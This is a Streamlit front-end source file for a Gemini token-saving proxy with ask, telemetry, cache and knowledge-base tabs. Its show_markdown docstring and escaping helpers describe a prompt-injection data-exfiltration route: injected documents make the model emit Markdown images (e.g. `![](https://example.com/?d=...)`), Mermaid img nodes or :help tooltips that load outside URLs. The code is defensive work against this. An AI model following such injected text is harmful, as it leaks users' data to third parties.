"""Simple Streamlit front-end for the FastAPI app.

Run the API first:   uvicorn main:app --reload
Then run this:       streamlit run ui.py
"""

import html
import re
import time
from datetime import datetime, time as dtime, timedelta, timezone
from html.entities import html5
from urllib.parse import quote

import requests
import streamlit as st

# Pull the pipeline names and status list straight from the backend code when this
# file lives in the same project; otherwise fall back to a free-text / empty list.
try:
    from compressor import pipeline

    PIPELINE_NAMES = sorted(pipeline.PIPELINES)
    DEFAULT_PIPELINE = pipeline.DEFAULT_PIPELINE
except Exception:
    PIPELINE_NAMES, DEFAULT_PIPELINE = [], ""

# The default request timeout: long enough for the API's 504 when Gemini doesn't answer. The
# longest is that wait for the longest GEMINI_TIMEOUT_SECONDS the API takes: requests raises
# OverflowError, not a RequestException, for a timeout past about 9.2e9 seconds.
try:
    from ask import MAX_TIMEOUT_SECONDS, ask_timeout

    DEFAULT_TIMEOUT = ask_timeout()
    LONGEST_TIMEOUT = 5 * MAX_TIMEOUT_SECONDS + 60  # as ask_timeout works it out
except Exception:
    DEFAULT_TIMEOUT = 660  # what ask.py works out for the API's default GEMINI_TIMEOUT_SECONDS
    LONGEST_TIMEOUT = 432_060  # and for its longest, a day

try:
    import db

    STATUS_NAMES = list(db.STATUSES)
except Exception:
    STATUS_NAMES = []

NO_COMPRESSION = "none"  # the preset that sends the prompt unchanged

# The compressed prompt can only be previewed when the compressor code is importable
# (this file lives in the same project as the API). The preview runs the same stages
# locally, without calling Gemini.
PREVIEW_AVAILABLE = bool(PIPELINE_NAMES)

CACHE_OPTIONS = {
    "off": "Off: always generate a fresh answer",
    "use": "Use: reuse a stored answer if the same (or a similar) prompt was asked before",
    "refresh": "Refresh: generate a fresh answer and replace the stored one",
}

st.set_page_config(page_title="Token Saver", layout="wide")
st.title("Token Saver")


# ------------------------------------------------------------------ helpers

def compressed_preview(prompt, system, compression):
    """Run the selected stages locally and return (compressed_text, compressed_system).

    Same stages the API runs, so this is what the model would get. One exception: the API may
    undo code compaction when it doesn't actually reduce the model's token count.
    """
    result = pipeline.compress(
        pipeline.Prompt(prompt, system or None), pipeline.resolve_stages(compression)
    )
    return result.render(), result.system


def send_request(body, prompt, compression, cache_mode):
    """POST the request to the API and add the result to the history."""
    try:
        with st.spinner("Waiting for Gemini..."):
            resp = requests.post(f"{api_url}/ask", json=body, timeout=timeout)
    # ValueError too: for a typo in the API base URL, like http://127.0.0..1:8000, urllib3
    # raises a LocationParseError, which requests passes on as it is
    except (requests.RequestException, ValueError) as exc:
        st.error(f"Could not reach the API: {literal(exc)}")
        return
    if resp.ok:
        data = resp.json()
        st.session_state.history.insert(
            0,
            {
                "time": datetime.now().strftime("%H:%M:%S"),
                "prompt": prompt,
                "compression": compression,
                "cache_mode": cache_mode,
                "kb": bool(body.get("kb")),
                "cache_status": data.get("cache_status"),
                "cache_hit": data.get("cache_hit"),
                "over_limit": data.get("over_limit", False),
                "text": data["text"],
                "request_id": data["request_id"],
            },
        )
    else:
        try:
            detail = resp.json().get("detail")
        except ValueError:
            detail = resp.text
        st.error(f"Request failed (HTTP {resp.status_code}). Failures are logged too.")
        if resp.status_code == 429:
            st.info("Rate limited by the upstream API, wait a bit and try again.")
        st.json(detail) if isinstance(detail, (dict, list)) else st.code(str(detail))


def load_cache():
    """Fetch the cache listing into session state (used by the Cache tab)."""
    try:
        resp = requests.get(f"{api_url}/cache", timeout=timeout)
        resp.raise_for_status()
        st.session_state.cache_data = resp.json()
        st.session_state.cache_error = None
    except (requests.RequestException, ValueError) as exc:
        st.session_state.cache_error = f"Could not load the cache: {literal(exc)}"
 
 
def delete_cache_entry(key):
    try:
        resp = requests.delete(f"{api_url}/cache/key/{key}", timeout=timeout)
        resp.raise_for_status()
        deleted = resp.json().get("deleted")
        st.session_state.cache_msg = "Entry deleted." if deleted else "That entry had already expired."
    except (requests.RequestException, ValueError) as exc:
        st.session_state.cache_msg = f"Could not delete the entry: {literal(exc)}"
    load_cache()
 
 
def clear_whole_cache():
    try:
        requests.delete(f"{api_url}/cache", timeout=timeout).raise_for_status()
        st.session_state.cache_msg = "Exact cache cleared."
    except (requests.RequestException, ValueError) as exc:
        st.session_state.cache_msg = f"Could not clear the cache: {literal(exc)}"
    st.session_state.confirm_clear = False
    load_cache()
 
def _set_action(name):
    st.session_state.pending_action = name
 

def privacy_summary():
    st.markdown(
        "- Your prompt (after any compression) **is sent to the upstream LLM (Gemini)**. "
        "Compressed prompts can still contain personal information.\n"
        "- This proxy is **not a privacy boundary**. Don't send anything you wouldn't send to Gemini directly.\n"
        "- Everything else runs locally: nothing is uploaded anywhere except the call to the model."
    )


# A blank line. Only \n line breaks count, so a text with \r ones has more of its `![` escaped.
BLANK_LINE = re.compile(r"(\n[ \t]*)(?=\n)")
# What could start a link definition: `[label]:` at the start of a line, after any indent (a list
# item's text can be indented any amount) and quote or list markers. The label has no unescaped
# bracket and can go on over lines. Streamlit strips the whitespace before the first line and skips
# a byte order mark. Lines in code count too, since where code ends depends on how Streamlit reads
# the blocks around it: a ``` in a :::note container ends at its :::.
DEFINITION = re.compile(r"(?<![^\n\r])(?:[^\S\n\r]|[\ufeff>*+.)0-9-])*\[(?:\\.|[^\\\[\]])*\]:", re.DOTALL)


def escape_images(text):
    r"""Escape `![` as `!\[` wherever it could start an image."""
    # An image is ![alt](url), ![alt][label] or ![label], and the last two need a link
    # definition ([label]: url) somewhere in the text. Escaping can make one, as a label can't have
    # a bracket in it: [a![b]: url isn't one, but [a!\[b]: url is. So it is looked for with every
    # `![` escaped, which makes every label that escaping only some of them, as below, can make.
    escaped = text.replace("![", "!\\[")
    if DEFINITION.search(escaped):
        return escaped
    # A paragraph ends at a blank line in any block, so an `![` with no `](` after it before
    # the next blank line can't start an image, however Streamlit reads the blocks around it
    parts = BLANK_LINE.split(text)
    for i, part in enumerate(parts):
        end = part.rfind("](") + 1
        parts[i] = part[:end].replace("![", "!\\[") + part[end:]
    return "".join(parts)


# A run of 3 or more backticks or tildes, which could open a fenced code block wherever it is on
# its line: after a list marker, a quote marker or a footnote label too. A backtick fence has no
# backtick after it on its line.
FENCE = r"(?:(?<!`)`{3,}(?![^`\r\n]*`)|(?<!~)~{3,})"
FENCE_RUN = re.compile(FENCE)
FENCE_AT_END = re.compile(FENCE + r"\Z")
# A fence, the spaces after it and the word after them, the language of its code block
FENCE_LANGUAGE = re.compile(FENCE + r"[ \t]*([^ \t\r\n]*)")
NEXT_WORD = re.compile(r"[ \t]+([^ \t\r\n]*)")
# A character reference as Markdown reads it: an entity name, or up to 7 decimal or 6 hex digits,
# and a ;. Markdown shows any other & as it is written, and html.unescape would read some of
# those too, raising past 4300 decimal digits.
REFERENCE = re.compile(r"&(?:#[0-9]{1,7}|#[xX][0-9A-Fa-f]{1,6}|([A-Za-z0-9]{1,31}));")


def read_references(text):
    """`text` with the character references Markdown reads replaced by their characters."""
    def read(ref):
        if ref.group(1) and ref.group(1) + ";" not in html5:  # not an entity name
            return ref.group()
        return html.unescape(ref.group())

    return REFERENCE.sub(read, text)


def escape_diagrams(text):
    """Put a `_` before the language of each fence Streamlit could draw as a Mermaid diagram."""
    # Streamlit draws a code block as a diagram when the word after the first `language-` in its
    # class name is mermaid, in any case. The class name is `language-` and then the language,
    # with character references like &#109; read, so {.language-mermaid} counts too. With a _
    # in front of the language, that word starts with _.
    def has_mermaid(word):
        return "mermaid" in read_references(word).lower()

    def plain(match):
        language = match.group(1)
        if not has_mermaid(language):
            # A fence at the end of the word has the next word as its language: in
            # [^~~~x]:~~~ mermaid the word after the first ~~~ is x]:~~~. The match ends at that
            # fence, so the _ goes right after it, and then _ is the language of its code block.
            after = FENCE_AT_END.search(language) and NEXT_WORD.match(text, match.end())
            if after and has_mermaid(after.group(1)):
                return match.group() + "_"
            return match.group()
        # A fence inside the language can open a code block too: [^~~~x]:~~~mermaid is a footnote
        # label and then a fence. Each gets a _ without a check of its own, which would read the
        # rest of the word again for every fence in it.
        return text[match.start():match.start(1)] + "_" + FENCE_RUN.sub(r"\g<0>_", language)

    return FENCE_LANGUAGE.sub(plain, text)


# The colons, some maybe escaped already, of a help directive: `:help[text]`, `::help[text]` or
# `:::help`. Of the directives Streamlit 1.67 shows, only :help[text] shows its text again as
# Markdown, in the tooltip of its help icon, so an image escaped in the text is loaded when the
# icon is hovered. The others are escaped too, in case a later Streamlit shows them that way.
HELP = re.compile(r"(?<![\\:])(?:(?:\\*:)+(?=help\[)|(?:\\*:){3,}(?=help(?![A-Za-z0-9_-])))")
COLON = re.compile(r"(?<!\\)((?:\\\\)*):")  # a colon after an even number of backslashes


def escape_help(text):
    r"""Escape the colons of each help directive, so `:help[` becomes `\:help[`."""
    return HELP.sub(lambda colons: COLON.sub(r"\1\\:", colons.group()), text)


def show_markdown(text):
    r"""Show an answer, a cached answer or a KB chunk as Markdown, without loading its images.

    The browser fetches a Markdown image as soon as it is shown, so a pasted document or a KB
    page that tells the model to add `![](https://example.com/?d=...)` could send data to any
    site. Every image starts with `![`, and escaping the bracket shows it as text instead.
    The text is shown in one piece, so lists and quotes keep their code and text. An `![`
    that can't start an image is left as it is, since code would show the backslash (Rust's
    `vec![1]`). So code shows it only where an image could start: before a `](` with no blank
    line between them, or anywhere in a text with a line that could start a link definition
    (`[label]: url`) once its `![` are escaped: `[label]:` at the start of the line, after any
    indent and quote or list markers, in code too, as in a TypeScript line
    `[key: string]: number;`. A `]:` after anything else, as in Python's `if stack[-1]:` or
    JavaScript's `{ [name]: value }`, can't start one.

    A Mermaid diagram loads images too (a node `A@{ img: "https://..." }`), so a code block
    whose language has mermaid in it, in any case, is shown as its code instead: a `_` goes
    before the language. A run of 3 or more backticks or tildes counts as a fence wherever it
    is on its line, so a line of code that looks like one (in a Markdown tutorial) shows the
    `_` too. So does a fence in a footnote label when the word after it has mermaid in it:
    `[^~~~x]:~~~mermaid` becomes `[^~~~_x]:~~~_mermaid`, a label that no longer matches the
    footnote's reference, `[^~~~x]`, so the footnote isn't shown and the reference shows as text.

    Streamlit shows `:help[text]` as a help icon whose tooltip shows the text as Markdown again,
    with its escapes read, so `:help[!\[x\](...)]` loads the image when the icon is hovered.
    Its colon is escaped (`\:help[`), as are the colons of `::help[` and `:::help`, so it is
    shown as text, and code shows the backslash.
    """
    st.markdown(escape_help(escape_diagrams(escape_images(str(text)))))


# An ASCII punctuation character, which Markdown shows as it is after a backslash
PUNCTUATION = re.compile(r"[!-/:-@\[-`{-~]")


def literal(text):
    """`text` with a backslash before each ASCII punctuation character, so Markdown reads none
    of its punctuation as markup: it can't show an image, a link or emphasis. Its line breaks
    and indents still count, and Streamlit still turns -- and -> into dashes and arrows and
    shortcodes like :smile: into emoji.

    For text that isn't Markdown, from the API, the KB or the user, in what Streamlit shows as
    Markdown: alerts, captions, metrics and expander labels. A page put into kb/user_corpus by
    hand can have `![x](https:...)` in its name, which the browser would load as an image in
    the label of a search hit, and an error can repeat what it was given.
    """
    return PUNCTUATION.sub(r"\\\g<0>", str(text))


def code_span(text):
    """`text` as a Markdown code span, which shows it as it is written."""
    # The fence is a run of backticks longer than any in the text, so none of those ends the span,
    # and the text is on one line: a blank line would end the paragraph, and the span with it, and so
    # would a line that starts a heading, a list or a quote
    text = re.sub(r"\r\n?|\n", " ", str(text))
    fence = "`" * (1 + max(map(len, re.findall("`+", text)), default=0))
    return f"{fence} {text} {fence}"


# ------------------------------------------------------------------ sidebar
api_url = st.sidebar.text_input("API base URL", "http://localhost:8000").rstrip("/")
timeout = st.sidebar.number_input(
    "Request timeout (s)", min_value=5, max_value=LONGEST_TIMEOUT, value=DEFAULT_TIMEOUT,
    help="By default long enough to get the API's timeout error (504) when Gemini doesn't answer: "
    "one /ask can make 5 Gemini calls in a row, each allowed GEMINI_TIMEOUT_SECONDS.",
)

st.sidebar.divider()
st.sidebar.subheader("Before you use this")
st.sidebar.warning(
    "Prompts are sent to an external LLM. Compression may remove information, "
    "and caching may return a stored answer. "
)

if "history" not in st.session_state:
    st.session_state.history = []  # newest first
if "pending" not in st.session_state:
    st.session_state.pending = None  # a request waiting for the user to review its compressed prompt

tab_ask, tab_telemetry, tab_cache, tab_kb = st.tabs(["Ask", "Telemetry", "Cache", "Knowledge Hub"])


# ---------------------------------------------------------------- Ask tab
with tab_ask:
    with st.expander("Privacy notice", expanded=False):
        privacy_summary()

    with st.container(border=True):
        prompt = st.text_area("Prompt", height=180, placeholder="Type your prompt here...")
        system = st.text_area(
            "System prompt (optional)", height=80, help="Sent as Gemini's system_instruction"
        )

        col_a, col_b = st.columns(2)
        with col_a:
            if PIPELINE_NAMES:
                compression = st.selectbox(
                    "Compression pipeline",
                    PIPELINE_NAMES,
                    index=PIPELINE_NAMES.index(DEFAULT_PIPELINE) if DEFAULT_PIPELINE in PIPELINE_NAMES else 0,
                    help=f"Choose '{NO_COMPRESSION}' to send your prompt unchanged. "
                    "The compression pipeline is open source and can be inspected.",
                )
            else:
                compression = st.text_input("Compression pipeline", DEFAULT_PIPELINE)
        with col_b:
            cache_mode = st.radio(
                "Response cache",
                list(CACHE_OPTIONS),
                format_func=CACHE_OPTIONS.get,
                index=0,
                help="Caching suits chatbots and helpbots. For creative work, where you may want "
                "different outcomes from the same prompt, leave it off.",
            )

        use_kb = st.checkbox(
            "Use knowledge base",
            help="Adds the closest knowledge-base chunks before the prompt (see the Knowledge Hub tab)",
        )

        review = st.checkbox(
            "Show me the compressed prompt before sending",
            value=True,
            disabled=not PREVIEW_AVAILABLE,
            help="Compression changes your prompt before the model sees it. With this on, you review "
            "the compressed version and choose whether to send it. Has no effect with the "
            f"'{NO_COMPRESSION}' pipeline."
            + ("" if PREVIEW_AVAILABLE else " Unavailable: the compressor code couldn't be imported here."),
        )

        reviews = review and PREVIEW_AVAILABLE and bool(compression) and compression != NO_COMPRESSION
        submitted = st.button("Compress" if reviews else "Send", type="primary", key="ask_submit")

    if submitted:
        st.session_state.pending = None  # a new submit replaces any request still under review
        compressing = bool(compression) and compression != NO_COMPRESSION
        if not prompt.strip():
            st.warning("Please enter a prompt.")
        else:
            body = {"prompt": prompt, "system": system.strip() or None, "cache": cache_mode}
            if compression:
                body["compression"] = compression
            if use_kb:
                body["kb"] = True
            if compressing and review and PREVIEW_AVAILABLE:
                st.session_state.pending = {
                    "body": body, "prompt": prompt, "compression": compression, "cache_mode": cache_mode,
                }
            else:
                send_request(body, prompt, compression, cache_mode)

    # ---- review step: show what compression did, then let the user decide
    action = st.session_state.pop("pending_action", None)
    pending = st.session_state.pending
    if pending and action == "cancel":
        st.session_state.pending = pending = None
        st.info("Cancelled. Nothing was sent.")
    elif pending and action in ("send", "send_none"):
        st.session_state.pending = None
        body = dict(pending["body"])
        compression_used = pending["compression"]
        if action == "send_none":
            body["compression"] = NO_COMPRESSION
            compression_used = NO_COMPRESSION
        send_request(body, pending["prompt"], compression_used, pending["cache_mode"])
        pending = None

    if pending:
        body = pending["body"]
        with st.container(border=True):
            st.subheader("Review before sending")
            st.caption(
                f"Pipeline `{pending['compression']}`. Nothing has been sent yet. This preview runs locally "
                "using the same stages as the API."
                + (" Knowledge-base chunks are added by the API when it sends, so they aren't shown here."
                   if body.get("kb") else "")
            )
            try:
                new_text, new_system = compressed_preview(
                    body["prompt"], body["system"], pending["compression"]
                )
            except Exception as exc:
                new_text = new_system = None
                st.error(f"Could not build the preview ({type(exc).__name__}). You can still cancel or send without compression.")

            if new_text is not None:
                if new_text == body["prompt"] and (new_system or None) == (body["system"] or None):
                    st.success("Compression made no changes to this prompt. It will be sent as you wrote it.")
                left, right = st.columns(2)
                left.markdown(f"**Your prompt** ({len(body['prompt']):,} characters)")
                left.code(body["prompt"], language=None, wrap_lines=True)
                right.markdown(f"**Compressed prompt that will be sent** ({len(new_text):,} characters)")
                right.code(new_text, language=None, wrap_lines=True)
                if (new_system or None) != (body["system"] or None):
                    st.markdown("**System instruction that will be sent** (your system prompt plus anything a stage added)")
                    st.code(new_system or "(none)", language=None, wrap_lines=True)
                st.caption(
                    "Check that every detail you need is still there. For code, the API may keep your original "
                    "formatting if compaction would not actually reduce the model's token count. The "
                    "token savings are shown in the Telemetry tab after sending."
                )

            b1, b2, b3 = st.columns(3)
            b1.button("Send compressed prompt", type="primary", disabled=new_text is None,
                      on_click=_set_action, args=("send",))
            b2.button(f"Send without compression ('{NO_COMPRESSION}')", on_click=_set_action, args=("send_none",))
            b3.button("Cancel", on_click=_set_action, args=("cancel",))

    for item in st.session_state.history:
        with st.container(border=True):
            st.caption(
                f"{item['time']} · pipeline: {code_span(item['compression'])} · cache: `{item['cache_mode']}` · "
                f"kb: `{'on' if item.get('kb') else 'off'}` · "
                f"request_id: {code_span(item['request_id'])}"
            )
            st.caption("🤖 AI-generated answer. It may be inaccurate, check anything important.")

            if item["cache_hit"]:
                st.info(
                    f"This answer came from the **{literal(item['cache_hit'])} cache**, not a fresh generation. "
                    "It was written for an earlier prompt"
                    + (" that only *means the same* as yours" if item["cache_hit"] == "semantic" else "")
                    + ". If you wanted a different answer, send again with cache set to **refresh** or **off**."
                )
            if item["compression"] and item["compression"] != NO_COMPRESSION:
                st.caption(
                    "Your prompt was compressed before sending. If this answer looks wrong or incomplete, "
                    f"retry with the '{NO_COMPRESSION}' pipeline and compare."
                )
            if item["over_limit"]:
                st.warning("This reply went over the requested output length.")

            with st.expander("Prompt (as you typed it)", expanded=False):
                st.text(item["prompt"])
            show_markdown(item["text"])
            st.caption(
                "Settings for this request were logged with the request_id above "
                "(pipeline, cache mode, token counts, cost, latency). The prompt text itself is not logged."
            )

    if st.session_state.history and st.button("Clear history"):
        st.session_state.history = []
        st.rerun()


# ---------------------------------------------------------- Telemetry tab
with tab_telemetry:
    st.caption(
        "Every request, including failures, is one row in a local SQLite database: status, model, "
        "tokens (raw, compressed, reported, cached), cost and latency. A hash of the prompt is kept "
        "for cache keys, never the prompt or answer text. You can also run `python db.py summary` in the CLI."
    )
    c1, c2, c3 = st.columns(3)
    model = c1.text_input("Model (optional)")
    if STATUS_NAMES:
        status = c2.selectbox("Status", ["(any)"] + STATUS_NAMES)
    else:
        status = c2.text_input("Status (optional)") or "(any)"
    use_dates = c3.checkbox("Filter by date (UTC)")

    since = until = None
    if use_dates:
        d1, d2 = st.columns(2)
        # today in UTC, to match the label (the pickers default to the local date), and
        # Until on the day after: it's exclusive, so the same day would be an empty range
        today = datetime.now(timezone.utc).date()
        start_date = d1.date_input("Since (inclusive)", value=today)
        end_date = d2.date_input("Until (exclusive)", value=today + timedelta(days=1))
        since = datetime.combine(start_date, dtime.min, tzinfo=timezone.utc).isoformat()
        until = datetime.combine(end_date, dtime.min, tzinfo=timezone.utc).isoformat()

    if st.button("Load summary"):
        params = {}
        if model:
            params["model"] = model
        if status and status != "(any)":
            params["status"] = status
        if since:
            params["since"] = since
        if until:
            params["until"] = until
        try:
            resp = requests.get(f"{api_url}/telemetry/summary", params=params, timeout=timeout)
        except (requests.RequestException, ValueError) as exc:
            st.error(f"Could not reach the API: {literal(exc)}")
        else:
            if resp.ok:
                data = resp.json()

                # Headline numbers that matter for transparency: do failures, compression
                # and caching change what users get?
                if isinstance(data, dict) and data.get("requests"):
                    comp, cache = data.get("compression", {}), data.get("cache", {})
                    m1, m2, m3, m4 = st.columns(4)
                    m1.metric("Requests", f"{data['requests']:,}")
                    sr = data.get("success_rate")
                    m2.metric("Success rate", f"{sr:.1%}" if sr is not None else "-")
                    saved = comp.get("saved_rate")
                    m3.metric("Input tokens saved by compression", f"{saved:.1%}" if saved is not None else "-")
                    hr = cache.get("hit_rate")
                    m4.metric("Cache hit rate", f"{hr:.1%}" if hr is not None else "-")
                    st.caption(
                        "Tokens saved is a cost measure, not a quality measure. If an answer looks off, "
                        "use its request_id to check which pipeline and cache mode were used."
                    )
                st.json(data)
            else:
                st.error(f"HTTP {resp.status_code}")
                st.code(resp.text)

# ---------------------------------------------------------------- Cache tab
with tab_cache:
    st.caption(
        "Answers stored by the exact-match cache. Keys are hashes of the request, so the original prompt "
        "is not stored here, only the answer text. Entries expire on their own after the TTL. "
        "Anyone who can reach the API can list and delete them."
    )
    st.button("Load / refresh", on_click=load_cache)
 
    message = st.session_state.pop("cache_msg", None)
    if message:
        st.info(message)
    if st.session_state.get("cache_error"):
        st.error(st.session_state.cache_error)
 
    cache_data = st.session_state.get("cache_data")
    if cache_data is None:
        st.write("Click **Load / refresh** to see what is cached.")
    else:
        if not cache_data.get("enabled"):
            st.warning("The exact cache is disabled on the server, so nothing is stored in it.")
        m1, m2, m3 = st.columns(3)
        m1.metric("Entries", f"{len(cache_data['entries']):,} / {cache_data['max_entries']:,}")
        m2.metric("TTL", f"{cache_data['ttl_seconds'] / 60:g} min")
        m3.metric("Size of stored answers", f"{sum(len(e['text']) for e in cache_data['entries']):,} chars")
 
        if not cache_data["entries"]:
            st.write("The exact cache is empty.")
        for entry in cache_data["entries"]:  # most recently used first
            with st.container(border=True):
                left, right = st.columns([6, 1])
                left.markdown(
                    f"{code_span(entry['key'][:12] + '…')} · expires in {entry['expires_in_seconds'] / 60:.1f} min"
                )
                left.caption(
                    f"input tokens {literal(entry['input_tokens_raw'])} raw / "
                    f"{literal(entry['input_tokens_compressed'])} compressed · output tokens "
                    f"{literal(entry['output_tokens']) if entry['output_tokens'] is not None else '-'}"
                )
                with left.expander("Cached answer"):
                    show_markdown(entry["text"])
                right.button("Delete", key=f"cache_del_{entry['key']}",
                             on_click=delete_cache_entry, args=(entry["key"],))
 
        if cache_data["entries"]:
            st.checkbox("I want to delete every entry in the exact cache", key="confirm_clear")
            st.button("Clear all", disabled=not st.session_state.get("confirm_clear"),
                      on_click=clear_whole_cache)
 
        if cache_data.get("semantic", {}).get("enabled"):
            st.info(
                "The similar-prompt (semantic) cache is on, but its entries can't be listed or deleted from "
                "here yet. It may still answer prompts that mean the same as one you deleted above. "
                "Use cache mode 'refresh' or 'off' to bypass it."
            )


# ------------------------------------------------------ Knowledge Hub tab
def kb_call(method, path, *, keep_error=False, **kwargs):
    """Call a /kb endpoint. Returns the JSON, or None after showing the error, or with
    `keep_error` after keeping it in st.session_state.kb_error for the tab to show."""
    try:
        resp = requests.request(method, f"{api_url}{path}", timeout=timeout, **kwargs)
    except (requests.RequestException, ValueError) as exc:
        error = [f"Could not reach the API: {literal(exc)}"]
    else:
        if resp.ok:
            return resp.json()
        try:
            detail = resp.json().get("detail")
        except ValueError:
            detail = resp.text
        error = [f"HTTP {resp.status_code}", detail]
    if keep_error:
        st.session_state.kb_error = error
    else:
        show_kb_error(*error)
    return None


def show_kb_error(message, *detail):
    """Show the error of a /kb call, and the detail the API sent with it, if it answered."""
    st.error(message)
    # Not as Markdown: an error can repeat what was sent, like the name of a page to delete
    for d in detail:
        st.json(d) if isinstance(d, (dict, list)) else st.code(str(d))


def wait_for_index(limit_seconds=180):
    """After a change, wait until the background rebuild is done.

    Every caller draws the page again right after (st.rerun), which wipes what is shown here,
    so the warning that the rebuild is still going, or an error from /kb/status, is kept for
    the tab to show, like kb_message.
    """
    with st.spinner("Rebuilding the knowledge-base index (embedding the pages)..."):
        deadline = time.monotonic() + limit_seconds
        while time.monotonic() < deadline:
            status = kb_call("GET", "/kb/status", keep_error=True)
            if status is None or status["state"] != "rebuilding":
                return status
            time.sleep(1)
    st.session_state.kb_warning = "Still rebuilding, press Refresh in a moment."
    return None


with tab_kb:
    st.caption(
        "Pages here are split into chunks and embedded. With **Use knowledge base** on (Ask tab), "
        "the closest chunks are added before the prompt. Built-in pages are read-only."
    )
    if msg := st.session_state.pop("kb_message", None):
        st.success(msg)
    if warning := st.session_state.pop("kb_warning", None):
        st.warning(warning)
    if error := st.session_state.pop("kb_error", None):
        show_kb_error(*error)

    listing = kb_call("GET", "/kb/pages")
    if listing is not None:
        status = listing["status"]
        c1, c2, c3, c4 = st.columns(4)
        c1.metric("Pages", len(listing["pages"]))
        c2.metric("Added by users", sum(p["source"] == "user" for p in listing["pages"]))
        c3.metric("Chunks in index", literal(status["chunks"]))
        if status["state"] == "rebuilding":
            c4.metric("Index", "Rebuilding...")
        elif status["state"] == "error":
            c4.metric("Index", "Rebuild failed")
        elif status["index_version"] is None:
            c4.metric("Index", "Missing")
        else:
            c4.metric("Index", "Up to date" if status["up_to_date"] else "Out of date")

        if status["state"] == "error":
            st.error(f"The last rebuild failed ({literal(status['error'])}), see logs/app.log.")
        elif status["state"] != "rebuilding" and (status["index_version"] is None or not status["up_to_date"]):
            st.warning("The index doesn't match the pages yet. Rebuild it so /ask uses the current pages.")

        b1, b2, _ = st.columns([1, 1, 4])
        if b1.button("Refresh"):
            st.rerun()
        if b2.button("Rebuild index"):
            if kb_call("POST", "/kb/rebuild") is not None:
                wait_for_index()
                st.rerun()

    # ------------------------------------------------------------- add a page
    st.subheader("Add a page")
    with st.form("kb_add_form", clear_on_submit=True):
        uploaded = st.file_uploader("Upload a file", type=["md", "markdown", "txt"])
        name = st.text_input("Page name", placeholder="Defaults to the file name, e.g. course-notes")
        text = st.text_area("Or paste the content (Markdown or plain text)", height=200)
        add = st.form_submit_button("Add page", type="primary")

    if add:
        content = text
        if uploaded is not None and not content.strip():
            try:
                content = uploaded.getvalue().decode("utf-8")
            except UnicodeDecodeError:
                st.error("That file isn't UTF-8 text.")
                content = ""
        page_name = name.strip() or (uploaded.name if uploaded is not None else "")
        if not page_name or not content.strip():
            st.warning("Give the page a name (or upload a file) and some content.")
        else:
            saved = kb_call("POST", "/kb/pages", json={"name": page_name, "text": content})
            if saved is not None:
                done = wait_for_index()
                verb = "Replaced" if saved["replaced"] else "Added"
                # "ready" is only the state of the server worker that answered, which may not be
                # the one rebuilding the index for this page
                if done is not None and done["state"] == "ready" and done["up_to_date"]:
                    st.session_state.kb_message = f"{verb} {literal(saved['name'])}, the index is up to date."
                else:  # the status under the message says whether the index matches the pages
                    st.session_state.kb_message = f"{verb} {literal(saved['name'])}."
                st.rerun()

    # ------------------------------------------------------------- the pages
    if listing is not None:
        st.subheader("Pages")
        st.dataframe(
            [
                {"Name": p["name"], "Source": "added" if p["source"] == "user" else "built-in",
                 "Characters": p["chars"]}
                for p in listing["pages"]
            ],
            width="stretch",
            hide_index=True,
        )
        user_pages = [p["name"] for p in listing["pages"] if p["source"] == "user"]
        if user_pages:
            d1, d2 = st.columns([3, 1])
            to_delete = d1.selectbox("Remove an added page", user_pages)
            d2.write("")  # lines the button up with the select box
            if d2.button("Delete", type="secondary"):
                if kb_call("DELETE", f"/kb/pages/{quote(to_delete)}") is not None:
                    wait_for_index()
                    st.session_state.kb_message = f"Removed {literal(to_delete)}."
                    st.rerun()

    # ------------------------------------------------------------- try it
    st.subheader("Search the knowledge base")
    st.caption("Shows the chunks /ask would add for a question, without calling Gemini.")
    with st.form("kb_search_form"):
        question = st.text_input("Question", placeholder="e.g. How do I read a query parameter?")
        k = st.slider("Chunks", 1, 10, 3)
        search = st.form_submit_button("Search")
    if search and question.strip():
        found = kb_call("GET", "/kb/search", params={"q": question, "k": k})
        if found is not None:
            added = {p["name"] for p in listing["pages"] if p["source"] == "user"} if listing else set()
            for hit in found["hits"]:
                label = f"{literal(hit['id'])} · score {hit['score']:.3f}" + (" · added" if hit["page"] in added else "")
                with st.expander(label, expanded=True):
                    show_markdown(hit["text"])